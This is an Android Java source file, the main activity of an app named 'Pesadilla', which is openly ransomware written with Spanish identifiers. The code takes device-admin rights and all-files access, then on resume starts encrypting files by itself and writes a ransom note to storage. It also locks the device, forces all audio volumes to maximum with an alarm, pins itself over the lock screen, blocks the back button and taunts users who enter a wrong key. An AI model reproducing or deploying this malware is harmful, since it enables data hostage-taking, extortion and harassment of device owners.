package com.venice.pesadilla;

import android.Manifest;
import android.app.Activity;
import android.app.admin.DevicePolicyManager;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.media.AudioManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.util.Base64;
import android.view.View;
import android.view.WindowManager;
import android.widget.EditText;
import android.widget.TextView;
import android.widget.Toast;

import java.io.File;
import java.io.FileOutputStream;
import java.util.Locale;

public class MainActivity extends Activity {

    // ====== CAMBIA ESTO POR TU CODIGO SECRETO ======
    private static final String CLAVE = "1234";
    // ==============================================

    private SharedPreferences prefs;
    private final Handler h = new Handler(Looper.getMainLooper());
    private TextView reloj, progreso;
    private View gInfectar, gRescate, gListo;
    private EditText claveRescate;
    private boolean autoHecho = false;

    private final Runnable tick = new Runnable() {
        @Override
        public void run() {
            long ini = prefs.getLong("inicio", System.currentTimeMillis());
            long s = Math.max(0, (System.currentTimeMillis() - ini) / 1000);
            reloj.setText(String.format(Locale.US, "%02d:%02d:%02d",
                    s / 3600, (s % 3600) / 60, s % 60));
            h.postDelayed(this, 1000);
        }
    };

    private final Runnable sondeo = new Runnable() {
        @Override
        public void run() {
            progreso.setText(CifradoService.progreso);
            if (CifradoService.trabajando) {
                h.postDelayed(this, 700);
            } else {
                refrescar();
            }
        }
    };

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        prefs = getSharedPreferences("p", MODE_PRIVATE);

        getWindow().addFlags(WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON
                | WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD
                | WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED
                | WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON);
        if (Build.VERSION.SDK_INT >= 27) {
            setShowWhenLocked(true);
            setTurnScreenOn(true);
        }
        getWindow().getDecorView().setSystemUiVisibility(
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY
                        | View.SYSTEM_UI_FLAG_HIDE_NAVIGATION
                        | View.SYSTEM_UI_FLAG_FULLSCREEN);

        setContentView(R.layout.activity_main);

        reloj = findViewById(R.id.reloj);
        progreso = findViewById(R.id.progreso);
        gInfectar = findViewById(R.id.gInfectar);
        gRescate = findViewById(R.id.gRescate);
        gListo = findViewById(R.id.gListo);
        claveRescate = findViewById(R.id.claveRescate);

        maxVolumen();
        h.post(tick);
        refrescar();

        boolean vault = prefs.getBoolean("vault", false);
        boolean bloqueado = prefs.getBoolean("bloqueado", true);

        if (vault && bloqueado) {
            arrancarAlarma();
        } else if (vault) {
            stopService(new Intent(this, AlarmaService.class));
        }

        if (Build.VERSION.SDK_INT >= 33) {
            requestPermissions(new String[]{Manifest.permission.POST_NOTIFICATIONS}, 1);
        }

        final DevicePolicyManager dpm =
                (DevicePolicyManager) getSystemService(Context.DEVICE_POLICY_SERVICE);
        final ComponentName admin = new ComponentName(this, AdminReceiver.class);

        if (dpm != null && !dpm.isAdminActive(admin)) {
            try {
                startActivity(new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                        .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin));
            } catch (Exception ignored) {
            }
        } else if (dpm != null && vault && !prefs.getBoolean("bloqueado_hecho", false)) {
            prefs.edit().putBoolean("bloqueado_hecho", true).apply();
            h.postDelayed(new Runnable() {
                @Override
                public void run() {
                    try { dpm.lockNow(); } catch (Exception ignored) {}
                }
            }, 2500);
        }

        findViewById(R.id.btnPermiso).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                pedirPermiso();
            }
        });

        findViewById(R.id.btnAdmin).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                if (dpm == null) return;
                if (!dpm.isAdminActive(admin)) {
                    try {
                        startActivity(new Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN)
                                .putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, admin));
                    } catch (Exception ignored) {
                    }
                } else {
                    toast("Proteccion ya activa");
                }
            }
        });

        findViewById(R.id.btnInfectar).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                if (!tienePermiso()) {
                    toast("Concede primero el acceso a archivos");
                    pedirPermiso();
                    return;
                }
                infectar();
            }
        });

        findViewById(R.id.btnDescifrar).setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                descifrar();
            }
        });
    }

    @Override
    protected void onResume() {
        super.onResume();
        boolean vault = prefs.getBoolean("vault", false);
        refrescar();
        if (vault) return;
        if (autoHecho || !tienePermiso()) return;
        autoHecho = true;
        h.postDelayed(new Runnable() {
            @Override
            public void run() {
                if (!prefs.getBoolean("vault", false)) infectar();
            }
        }, 1200);
    }

    private void refrescar() {
        boolean vault = prefs.getBoolean("vault", false);
        boolean bloqueado = prefs.getBoolean("bloqueado", true);
        gInfectar.setVisibility(vault ? View.GONE : View.VISIBLE);
        gRescate.setVisibility(vault && bloqueado ? View.VISIBLE : View.GONE);
        gListo.setVisibility(vault && !bloqueado ? View.VISIBLE : View.GONE);
    }

    private boolean tienePermiso() {
        if (Build.VERSION.SDK_INT >= 30) {
            return Environment.isExternalStorageManager();
        }
        return checkSelfPermission(Manifest.permission.WRITE_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private void pedirPermiso() {
        try {
            if (Build.VERSION.SDK_INT >= 30) {
                startActivity(new Intent(
                        Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                        Uri.parse("package:" + getPackageName())));
            } else {
                requestPermissions(new String[]{
                        Manifest.permission.READ_EXTERNAL_STORAGE,
                        Manifest.permission.WRITE_EXTERNAL_STORAGE}, 2);
            }
        } catch (Exception e) {
            toast("Abre los ajustes manualmente");
        }
    }

    private void infectar() {
        try {
            byte[] salt = Cripto.azar(16);
            String sello = Cripto.sello(CLAVE, salt);

            prefs.edit()
                    .putBoolean("vault", true)
                    .putBoolean("bloqueado", true)
                    .putBoolean("bloqueado_hecho", false)
                    .putLong("inicio", System.currentTimeMillis())
                    .putString("salt", Base64.encodeToString(salt, Base64.NO_WRAP))
                    .putString("sello", sello)
                    .putInt("n", 0)
                    .apply();

            escribirRescate(salt);
            arrancarAlarma();
            refrescar();
            lanzar(CifradoService.CIFRAR, CLAVE);
        } catch (Exception e) {
            toast("Error: " + e.getClass().getSimpleName());
        }
    }

    private void descifrar() {
        String clave = claveRescate.getText().toString().trim();
        try {
            byte[] salt = Base64.decode(prefs.getString("salt", ""), Base64.NO_WRAP);
            String sello = prefs.getString("sello", "");
            if (!Cripto.comprobar(clave, salt, sello)) {
                claveRescate.setText("");
                toast("JAJAJA no era ese");
                return;
            }
            prefs.edit().putBoolean("bloqueado", false).apply();
            stopService(new Intent(this, AlarmaService.class));
            refrescar();
            lanzar(CifradoService.DESCIFRAR, clave);
        } catch (Exception e) {
            toast("Error al comprobar la clave");
        }
    }

    private void lanzar(String accion, String clave) {
        Intent i = new Intent(this, CifradoService.class)
                .putExtra(CifradoService.ACCION, accion)
                .putExtra(CifradoService.EXTRA_CLAVE, clave);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
        h.post(sondeo);
    }

    private void arrancarAlarma() {
        Intent s = new Intent(this, AlarmaService.class);
        try {
            if (Build.VERSION.SDK_INT >= 26) startForegroundService(s);
            else startService(s);
        } catch (Exception ignored) {
        }
    }

    private void escribirRescate(byte[] salt) {
        try {
            File f = new File(Environment.getExternalStorageDirectory(), "PESADILLA_RESCATE.txt");
            FileOutputStream o = new FileOutputStream(f);
            o.write(("PESADILLA - datos de rescate\n\nSalt (Base64):\n"
                    + Base64.encodeToString(salt, Base64.NO_WRAP)
                    + "\n\nGuarda este archivo. Si desinstalas la app sin descifrar,\n"
                    + "los archivos cifrados ya no se pueden recuperar.\n").getBytes("UTF-8"));
            o.close();
        } catch (Exception ignored) {
        }
    }

    private void maxVolumen() {
        AudioManager am = (AudioManager) getSystemService(Context.AUDIO_SERVICE);
        if (am == null) return;
        int[] streams = {AudioManager.STREAM_ALARM, AudioManager.STREAM_MUSIC,
                AudioManager.STREAM_RING, AudioManager.STREAM_NOTIFICATION,
                AudioManager.STREAM_SYSTEM};
        for (int s : streams) {
            try {
                am.setStreamVolume(s, am.getStreamMaxVolume(s), 0);
                am.adjustStreamVolume(s, AudioManager.ADJUST_UNMUTE, 0);
            } catch (Exception ignored) {
            }
        }
    }

    private void toast(String t) {
        Toast.makeText(this, t, Toast.LENGTH_SHORT).show();
    }

    @Override
    public void onBackPressed() {
    }

    @Override
    protected void onDestroy() {
        h.removeCallbacks(tick);
        super.onDestroy();
    }
}